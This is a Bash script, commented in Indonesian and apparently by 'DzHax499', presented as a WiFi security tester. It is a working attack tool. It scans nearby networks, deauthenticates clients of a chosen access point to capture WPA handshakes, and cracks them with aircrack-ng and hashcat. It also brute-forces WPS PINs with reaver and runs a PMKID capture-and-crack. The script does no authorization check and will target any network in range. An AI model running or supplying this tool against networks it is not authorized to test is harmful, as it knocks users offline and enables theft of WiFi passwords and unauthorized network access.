#!/usr/bin/env bash
# ==============================================================
#  DzHax499 - WiFi Security Tester v1.0
#  Author  : DzHax499
#  Desc    : Audit keamanan WiFi (deteksi tipe keamanan,
#            info jaringan, capture handshake, crack password,
#            WPS attack, PMKID attack)
#  Usage   : sudo bash wifi_tester.sh
#  Require : aircrack-ng, reaver, hcxtools, hcxdumptool
# EDITS? just fork and update
# ==============================================================

# ---------- Warna ----------
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; MAGENTA='\033[0;35m'; CYAN='\033[0;36m'
WHITE='\033[1;37m'; NC='\033[0m'

WORKDIR="/tmp/dzhax"
CAPDIR="$WORKDIR/captures"
mkdir -p "$CAPDIR"

# ---------- Banner ASCII DzHax499 ----------
banner() {
    clear
    cat <<'EOF'
 ██████╗ ███████╗██╗  ██╗ █████╗ ██╗  ██╗██████╗
 ██╔══██╗╚══███╔╝██║  ██║██╔══██╗╚██╗██╔╝██╔══██╗
 ██║  ██║  ███╔╝ ███████║███████║ ╚███╔╝ ██████╔╝
 ██║  ██║ ███╔╝  ██╔══██║██╔══██║ ██╔██╗ ██╔══██╗
 ██████╔╝███████╗██║  ██║██║  ██║██╔╝ ██╗██║  ██║
 ╚═════╝ ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝  ╚═╝  ╚═╝╚═╝  ╚═╝
EOF
    echo -e "${CYAN}════════════════════════════════════════════════════════════${NC}"
    echo -e "${WHITE}   WiFi Security Tester v1.0  |  Author: ${MAGENTA}DzHax499${NC}"
    echo -e "${YELLOW}   [*] Mode : Penetration Testing${NC}"
    echo -e "${CYAN}════════════════════════════════════════════════════════════${NC}"
    echo ""
}

pause() { echo ""; read -rp "Tekan [Enter] untuk lanjut..." _; }

# ---------- Pemeriksaan awal ----------
check_root() {
    if [ "$(id -u)" -ne 0 ]; then
        echo -e "${RED}[!] Jalankan sebagai root: sudo bash $0${NC}"
        exit 1
    fi
}

check_tools() {
    local tools=(airmon-ng airodump-ng aireplay-ng aircrack-ng iw)
    local missing=()
    for t in "${tools[@]}"; do
        command -v "$t" >/dev/null 2>&1 || missing+=("$t")
    done
    if [ ${#missing[@]} -gt 0 ]; then
        echo -e "${RED}[!] Tool belum terinstall: ${missing[*]}${NC}"
        echo -e "${YELLOW}    Install: sudo apt update && sudo apt install -y aircrack-ng${NC}"
        exit 1
    fi
}

# ---------- Interface & Monitor Mode ----------
detect_iface() {
    echo -e "${YELLOW}[*] Mendeteksi interface wireless...${NC}"
    IFACES=($(iw dev 2>/dev/null | awk '/Interface/{print $2}'))
    [ ${#IFACES[@]} -eq 0 ] && IFACES=($(airmon-ng 2>/dev/null | awk 'NR>2 && $1 ~ /^[a-z0-9]+$/{print $1}'))
    if [ ${#IFACES[@]} -eq 0 ]; then
        echo -e "${RED}[!] Tidak ada interface wireless ditemukan.${NC}"
        exit 1
    fi
    echo -e "${GREEN}[+] Interface ditemukan:${NC}"
    for i in "${!IFACES[@]}"; do
        echo "    [$((i+1))] ${IFACES[$i]}"
    done
    read -rp "Pilih interface [1-${#IFACES[@]}]: " sel
    IFACE="${IFACES[$((sel-1))]}"
}

monitor_on() {
    [ -n "$MONIF" ] && iw dev "$MONIF" info >/dev/null 2>&1 && return 0
    echo -e "${YELLOW}[*] Mengaktifkan monitor mode pada $IFACE...${NC}"
    airmon-ng check kill >/dev/null 2>&1
    airmon-ng start "$IFACE" >/dev/null 2>&1
    sleep 2
    MONIF=$(iw dev 2>/dev/null | awk '/Interface/{print $2}' | grep -i mon | head -1)
    [ -z "$MONIF" ] && MONIF="${IFACE}mon"
    echo -e "${GREEN}[+] Monitor mode aktif: $MONIF${NC}"
}

monitor_off() {
    [ -n "$MONIF" ] && airmon-ng stop "$MONIF" >/dev/null 2>&1
    [ -n "$IFACE" ] && airmon-ng stop "$IFACE" >/dev/null 2>&1
    service NetworkManager restart >/dev/null 2>&1 || systemctl restart NetworkManager >/dev/null 2>&1
}

cleanup() {
    echo ""; echo -e "${YELLOW}[*] Cleanup...${NC}"
    monitor_off
}
trap cleanup EXIT INT TERM

# ---------- Deteksi tipe keamanan ----------
sec_label() {
    case "$1" in
        *WPA3*) echo "WPA3" ;;
        *WPA2*) echo "WPA2" ;;
        *WPA*)  echo "WPA" ;;
        *WEP*)  echo "WEP" ;;
        *OPN*)  echo "OPEN" ;;
        *)      echo "UNKNOWN" ;;
    esac
}

# ---------- Menu 1: Scan jaringan ----------
scan_networks() {
    monitor_on
    echo -e "${YELLOW}[*] Scanning 30 detik (2.4 GHz, semua channel)...${NC}"
    rm -f /tmp/dzhax_scan*
    timeout 30 airodump-ng "$MONIF" --write /tmp/dzhax_scan --write-format csv >/dev/null 2>&1
    local csv="/tmp/dzhax_scan-01.csv"
    if [ ! -f "$csv" ]; then
        echo -e "${RED}[!] Gagal mendapatkan hasil scan.${NC}"
        pause; return 1
    fi
    sed -i 's/\r$//' "$csv"

    NET_COUNT=0
    unset NET_BSSID NET_CH NET_SEC NET_CIPHER NET_AUTH NET_PWR NET_ESSID NET_PRV
    while IFS='|' read -r bssid ch prv cipher auth pwr essid; do
        NET_COUNT=$((NET_COUNT+1))
        NET_BSSID[$NET_COUNT]="$bssid"
        NET_CH[$NET_COUNT]="$ch"
        NET_PRV[$NET_COUNT]="$prv"
        NET_CIPHER[$NET_COUNT]="$cipher"
        NET_AUTH[$NET_COUNT]="$auth"
        NET_PWR[$NET_COUNT]="$pwr"
        NET_ESSID[$NET_COUNT]="$essid"
        NET_SEC[$NET_COUNT]="$(sec_label "$prv")"
    done < <(awk -F',' '/^#* *BSSID/{ap=1;next} /^Station MAC/{ap=0}
        ap && $1 ~ /^[0-9A-Fa-f]{2}:/{
            gsub(/^ +| +$/,"",$1); gsub(/^ +| +$/,"",$4)
            gsub(/^ +| +$/,"",$6); gsub(/^ +| +$/,"",$7)
            gsub(/^ +| +$/,"",$8); gsub(/^ +| +$/,"",$9)
            gsub(/^ +| +$/,"",$14)
            print $1"|"$4"|"$6"|"$7"|"$8"|"$9"|"$14
        }' "$csv")

    echo ""
    printf "${WHITE}%-4s %-18s %-4s %-8s %-6s %-10s %s${NC}\n" "No" "BSSID" "CH" "Security" "PWR" "Cipher" "ESSID"
    printf '%.0s-' {1..75}; echo ""
    for ((i=1; i<=NET_COUNT; i++)); do
        printf "%-4s ${CYAN}%-18s${NC} %-4s %-8s %-6s %-10s %s\n" \
            "$i" "${NET_BSSID[$i]}" "${NET_CH[$i]}" "${NET_SEC[$i]}" \
            "${NET_PWR[$i]}dBm" "${NET_CIPHER[$i]}" "${NET_ESSID[$i]}"
    done
    echo ""
    pause
}

# ---------- Menu 2: Pilih target ----------
require_target() {
    if [ -z "$T_BSSID" ]; then
        echo -e "${RED}[!] Pilih target dulu (menu 1 lalu 2).${NC}"
        return 1
    fi
    return 0
}

select_target() {
    [ "$NET_COUNT" -gt 0 ] 2>/dev/null || { echo -e "${RED}[!] Scan dulu (menu 1).${NC}"; pause; return 1; }
    read -rp "Pilih nomor target: " n
    if ! [[ "$n" =~ ^[0-9]+$ ]] || [ "$n" -lt 1 ] || [ "$n" -gt "$NET_COUNT" ]; then
        echo -e "${RED}[!] Pilihan tidak valid.${NC}"; return 1
    fi
    T_BSSID="${NET_BSSID[$n]}"; T_CH="${NET_CH[$n]}"; T_ESSID="${NET_ESSID[$n]}"
    T_SEC="${NET_SEC[$n]}"; T_PRV="${NET_PRV[$n]}"
    T_CIPHER="${NET_CIPHER[$n]}"; T_AUTH="${NET_AUTH[$n]}"; T_PWR="${NET_PWR[$n]}"
    echo -e "${GREEN}[+] Target: $T_ESSID ($T_BSSID) CH $T_CH [$T_SEC]${NC}"
    pause
}

# ---------- Menu 3: Info detail target ----------
target_info() {
    require_target || { pause; return; }
    echo -e "${CYAN}══════════ Info Target ══════════${NC}"
    echo -e "  ESSID     : ${WHITE}$T_ESSID${NC}"
    echo -e "  BSSID     : $T_BSSID"
    echo -e "  Channel   : $T_CH"
    echo -e "  Keamanan  : ${YELLOW}$T_SEC${NC} (Privacy: $T_PRV)"
    echo -e "  Cipher    : $T_CIPHER"
    echo -e "  Auth      : $T_AUTH"
    echo -e "  Signal    : $T_PWR dBm"
    pause
}

# ---------- Menu 4: Capture handshake ----------
capture_handshake() {
    require_target || { pause; return; }
    monitor_on
    local dur essid_safe stamp cap APID
    read -rp "Durasi capture (detik) [60]: " dur
    dur=${dur:-60}
    essid_safe=$(echo "$T_ESSID" | tr ' /\\' '___')
    stamp=$(date +%Y%m%d_%H%M%S)
    cap="$CAPDIR/${essid_safe:-target}_$stamp"

    echo -e "${YELLOW}[*] Capture handshake: $T_ESSID (CH $T_CH) selama ${dur}s${NC}"
    airodump-ng "$MONIF" -c "$T_CH" --bssid "$T_BSSID" -w "$cap" --write-format cap >/dev/null 2>&1 &
    APID=$!
    sleep 8
    echo -e "${MAGENTA}[*] Kirim deauth broadcast untuk memicu re-authentication...${NC}"
    aireplay-ng -0 8 -a "$T_BSSID" "$MONIF" >/dev/null 2>&1
    sleep $(( dur-8 > 0 ? dur-8 : 0 ))
    kill "$APID" 2>/dev/null; wait "$APID" 2>/dev/null

    CAPFILE=$(ls "${cap}"-01.cap 2>/dev/null)
    if [ -z "$CAPFILE" ]; then
        echo -e "${RED}[!] Capture gagal.${NC}"; pause; return 1
    fi
    if aircrack-ng "$CAPFILE" 2>/dev/null | grep -q "handshake"; then
        echo -e "${GREEN}[+] Handshake tertangkap! File: $CAPFILE${NC}"
    else
        echo -e "${YELLOW}[!] Belum ada handshake. Ulangi dengan durasi lebih lama / deauth lebih agresif.${NC}"
    fi
    pause
}

# ---------- Menu 5: Crack password ----------
crack_capture() {
    if [ -z "$CAPFILE" ] || [ ! -f "$CAPFILE" ]; then
        echo -e "${YELLOW}[!] Belum ada hasil capture. Masukkan path file .cap manual:${NC}"
        read -rp "Path file .cap: " CAPFILE
        [ -f "$CAPFILE" ] || { echo -e "${RED}[!] File tidak ada.${NC}"; return 1; }
    fi
    local wl
    read -rp "Path wordlist [default: /usr/share/wordlists/rockyou.txt]: " wl
    wl=${wl:-/usr/share/wordlists/rockyou.txt}
    if [ ! -f "$wl" ]; then
        if [ -f /usr/share/wordlists/rockyou.txt.gz ]; then
            echo -e "${YELLOW}[*] Mengextract rockyou.txt...${NC}"
            gunzip -k /usr/share/wordlists/rockyou.txt.gz 2>/dev/null
        else
            echo -e "${RED}[!] Wordlist tidak ada. Install: sudo apt install wordlists${NC}"
            return 1
        fi
        wl=/usr/share/wordlists/rockyou.txt
    fi

    echo -e "${YELLOW}[*] Mulai cracking dengan aircrack-ng...${NC}"
    aircrack-ng -w "$wl" "$CAPFILE"

    if command -v hcxpcapngtool >/dev/null 2>&1 && command -v hashcat >/dev/null 2>&1; then
        read -rp "Konversi ke format hashcat (mode 22000)? [y/N]: " hc
        if [[ "$hc" =~ ^[yY] ]]; then
            hcxpcapngtool "$CAPFILE" -o "$CAPDIR/hash.hc22000" >/dev/null 2>&1
            echo -e "${YELLOW}[*] Menjalankan: hashcat -m 22000 $CAPDIR/hash.hc22000 $wl${NC}"
            hashcat -m 22000 "$CAPDIR/hash.hc22000" "$wl" --force
        fi
    fi
    pause
}

# ---------- Menu 6: Serangan WPS ----------
wps_attack() {
    monitor_on
    if ! command -v wash >/dev/null 2>&1; then
        echo -e "${YELLOW}[!] wash belum ada. Install: sudo apt install reaver${NC}"
        pause; return
    fi
    echo -e "${YELLOW}[*] Scan AP dengan WPS aktif (15 detik)...${NC}"
    timeout 15 wash -i "$MONIF" | tee /tmp/dzhax_wash.txt
    echo ""
    read -rp "BSSID target WPS (AA:BB:CC:DD:EE:FF): " wb
    read -rp "Channel: " wc
    [ -z "$wb" ] && { echo -e "${RED}[!] Batal.${NC}"; return; }
    echo -e "${YELLOW}[*] Reaver brute force PIN (proses lama, bisa berjam-jam)...${NC}"
    reaver -i "$MONIF" -b "$wb" -c "$wc" -vv
    pause
}

# ---------- Menu 7: PMKID attack ----------
pmkid_attack() {
    monitor_on
    if ! command -v hcxdumptool >/dev/null 2>&1; then
        echo -e "${YELLOW}[!] hcxdumptool belum ada. Install: sudo apt install hcxdumptool hcxtools${NC}"
        pause; return
    fi
    echo -e "${YELLOW}[*] Capture PMKID 60 detik (stealthy, tanpa butuh client)...${NC}"
    timeout 60 hcxdumptool -i "$MONIF" -o "$CAPDIR/pmkid.pcapng" --enable_status=1
    hcxpcapngtool "$CAPDIR/pmkid.pcapng" -o "$CAPDIR/pmkid.hc22000" >/dev/null 2>&1
    if [ -s "$CAPDIR/pmkid.hc22000" ]; then
        echo -e "${GREEN}[+] PMKID hash tersimpan: $CAPDIR/pmkid.hc22000${NC}"
        read -rp "Path wordlist [default: /usr/share/wordlists/rockyou.txt]: " wl
        wl=${wl:-/usr/share/wordlists/rockyou.txt}
        hashcat -m 22000 "$CAPDIR/pmkid.hc22000" "$wl" --force
    else
        echo -e "${YELLOW}[!] Tidak ada PMKID tertangkap (AP mungkin tidak support PMKID).${NC}"
    fi
    pause
}

# ---------- Menu utama ----------
main_menu() {
    while true; do
        banner
        echo -e "${GREEN}  1)${NC} Scan jaringan WiFi (deteksi tipe keamanan)"
        echo -e "${GREEN}  2)${NC} Pilih target"
        echo -e "${GREEN}  3)${NC} Info detail target"
        echo -e "${GREEN}  4)${NC} Capture handshake (deauth)"
        echo -e "${GREEN}  5)${NC} Crack password (aircrack-ng / hashcat)"
        echo -e "${GREEN}  6)${NC} Serangan WPS (wash + reaver)"
        echo -e "${GREEN}  7)${NC} PMKID attack (hcxdumptool)"
        echo -e "${GREEN}  8)${NC} Matikan monitor mode & keluar"
        echo -e "${CYAN}-----------------------------------${NC}"
        printf "Target saat ini: "
        if [ -n "$T_BSSID" ]; then
            echo -e "${MAGENTA}${T_ESSID:-?} (${T_BSSID}) [${T_SEC}]${NC}"
        else
            echo -e "${YELLOW}belum dipilih${NC}"
        fi
        read -rp "Pilih menu [1-8]: " m
        case "$m" in
            1) scan_networks ;;
            2) select_target ;;
            3) target_info ;;
            4) capture_handshake ;;
            5) crack_capture ;;
            6) wps_attack ;;
            7) pmkid_attack ;;
            8) echo -e "${GREEN}[+] Selesai.${NC}"; exit 0 ;;
            *) echo -e "${RED}[!] Menu tidak valid.${NC}"; sleep 1 ;;
        esac
    done
}

# ---------- START ----------
check_root
check_tools
banner
detect_iface
monitor_on
main_menu